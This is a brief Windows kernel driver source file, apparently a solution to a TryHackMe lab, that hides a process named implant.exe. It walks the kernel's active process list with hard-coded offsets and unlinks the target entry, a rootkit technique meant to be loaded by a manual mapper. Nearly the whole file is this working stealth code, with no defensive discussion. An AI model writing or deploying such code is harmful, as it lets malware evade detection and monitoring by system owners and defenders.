/* TryHackMe Kernel Blackout lab: hide only implant.exe on Windows build 17763. */
#include <ntddk.h>

#define ACTIVE_LINKS_OFFSET 0x2e8
#define IMAGE_NAME_OFFSET   0x450
#define MAX_PROCESSES       2048

NTSTATUS DriverEntry(PDRIVER_OBJECT driver, PUNICODE_STRING registry_path)
{
    PLIST_ENTRY head;
    PLIST_ENTRY link;
    ULONG count = 0;

    /* The lab's manual mapper invokes DriverEntry without a driver object. */
    UNREFERENCED_PARAMETER(driver);
    UNREFERENCED_PARAMETER(registry_path);

    head = (PLIST_ENTRY)((PUCHAR)PsInitialSystemProcess + ACTIVE_LINKS_OFFSET);
    link = head->Flink;

    while (link != head && count++ < MAX_PROCESSES) {
        PEPROCESS process = (PEPROCESS)((PUCHAR)link - ACTIVE_LINKS_OFFSET);
        const char *name = (const char *)((PUCHAR)process + IMAGE_NAME_OFFSET);

        if (RtlCompareMemory(name, "implant.exe", 11) == 11 && name[11] == '\0') {
            PLIST_ENTRY previous = link->Blink;
            PLIST_ENTRY following = link->Flink;

            previous->Flink = following;
            following->Blink = previous;
            link->Flink = link;
            link->Blink = link;
            return STATUS_SUCCESS;
        }

        link = link->Flink;
    }

    return STATUS_NOT_FOUND;
}
